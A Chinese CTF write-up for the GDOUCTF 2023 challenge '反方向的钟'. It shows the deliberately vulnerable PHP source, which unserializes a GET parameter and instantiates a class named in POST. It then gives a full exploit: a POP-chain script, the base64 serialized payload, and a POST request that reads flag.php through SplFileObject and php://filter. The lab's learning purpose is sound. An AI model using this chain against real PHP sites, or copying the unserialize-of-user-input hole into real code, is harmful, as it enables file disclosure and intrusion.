---
title: "[GDOUCTF 2023] 反方向的钟：反序列化 POP 链借 SplFileObject + php://filter 读出 flag"
date: 2026-12-10 15:57:49 +0800
categories: [CTF竞赛]
tags: [PHP反序列化, POP链, __wakeup, SplFileObject, php://filter, GDOUCTF]
---

一道把反序列化 POP 链和 PHP 伪协议读源码接在一起的题。源码里 school 类的 __wakeup 会调 department->hahaha()，三个条件全满足才进入 IPO()，而 IPO() 里一句 echo new $_POST['a']($_POST['b']) 是关键——类名可控、参数可控，等于给了你实例化任意原生类的能力。构造思路从尾部往前拼：teacher(name=ing,rank=department) 塞进 classroom(leader)，classroom(name='one class') 再塞进 school(department)，headmaster='ong'，这样 unserialize 一触发 __wakeup 就层层通过检查。最后 a 传 SplFileObject、b 传 php://filter/convert.base64-encode/resource=flag.php，把 flag.php 源码读成 base64 打出来，解码即 NSSCTF{5787bc9a-3eb7-4633-a066-d39dd3279b17}。文中完整给出三个类的 exp、base64 序列化串（含 private 属性用 \0 包裹的正确写法）、最终 GET+POST 组合和两步回显截图，适合把 __wakeup 触发顺序、private 属性序列化格式、SplFileObject 当文件读这三件事一次性串清楚。
```
 <?php
error_reporting(0);
highlight_file(__FILE__);
// flag.php
class teacher{
    public $name;
    public $rank;
    private $salary;
    public function __construct($name,$rank,$salary = 10000){
        $this->name = $name;
        $this->rank = $rank;
        $this->salary = $salary;
    }
}

class classroom{
    public $name;
    public $leader;
    public function __construct($name,$leader){
        $this->name = $name;
        $this->leader = $leader;
    }
    public function hahaha(){
        if($this->name != 'one class' or $this->leader->name != 'ing' or $this->leader->rank !='department'){
            return False;
        }
        else{
            return True;
        }
    }
}

class school{
    public $department;
    public $headmaster;
    public function __construct($department,$ceo){
        $this->department = $department;
        $this->headmaster = $ceo;
    }
    public function IPO(){
        if($this->headmaster == 'ong'){
            echo "Pretty Good ! Ctfer!\n";
            echo new $_POST['a']($_POST['b']);
        }
    }
    public function __wakeup(){
        if($this->department->hahaha()) {
            $this->IPO();
        }
    }
}

if(isset($_GET['d'])){
    unserialize(base64_decode($_GET['d']));
}
?>
```
exp
```
<?php
class teacher{
    public $name = 'ing';
    public $rank = 'department';
    private $salary;
}

class classroom{
    public $name = 'one class';
    public $leader;

}

class school{
    public $department;
    public $headmaster= 'ong';
}
$a = new school();
$a -> department = new classroom();
$a -> department -> leader = new teacher();
echo base64_encode(serialize($a));

//Tzo2OiJzY2hvb2wiOjI6e3M6MTA6ImRlcGFydG1lbnQiO086OToiY2xhc3Nyb29tIjoyOntzOjQ6Im5hbWUiO3M6OToib25lIGNsYXNzIjtzOjY6ImxlYWRlciI7Tzo3OiJ0ZWFjaGVyIjozOntzOjQ6Im5hbWUiO3M6MzoiaW5nIjtzOjQ6InJhbmsiO3M6MTA6ImRlcGFydG1lbnQiO3M6MTU6IgB0ZWFjaGVyAHNhbGFyeSI7Tjt9fXM6MTA6ImhlYWRtYXN0ZXIiO3M6Mzoib25nIjt9
```
```
get: ?d=Tzo2OiJzY2hvb2wiOjI6e3M6MTA6ImRlcGFydG1lbnQiO086OToiY2xhc3Nyb29tIjoyOntzOjQ6Im5hbWUiO3M6OToib25lIGNsYXNzIjtzOjY6ImxlYWRlciI7Tzo3OiJ0ZWFjaGVyIjozOntzOjQ6Im5hbWUiO3M6MzoiaW5nIjtzOjQ6InJhbmsiO3M6MTA6ImRlcGFydG1lbnQiO3M6MTU6IgB0ZWFjaGVyAHNhbGFyeSI7Tjt9fXM6MTA6ImhlYWRtYXN0ZXIiO3M6Mzoib25nIjt9

POST: a=SplFileObject&b=php://filter/convert.base64-encode/resource=flag.php
```
![image-20261210155724-htd0jpb](https://toxic1-sudo.github.io/assets/posts/gdouctf2023-fanfangxiangdezhong/image-20261210155724-htd0jpb.png)
```
PD9waHANCiRmbGFnID0gIk5TU0NURns1Nzg3YmM5YS0zZWI3LTQ2MzMtYTA2Ni1kMzlkZDMyNzliMTd9IjsNCj8+DQo=
```
![image-20261210155749-sbui3tb](https://toxic1-sudo.github.io/assets/posts/gdouctf2023-fanfangxiangdezhong/image-20261210155749-sbui3tb.png)
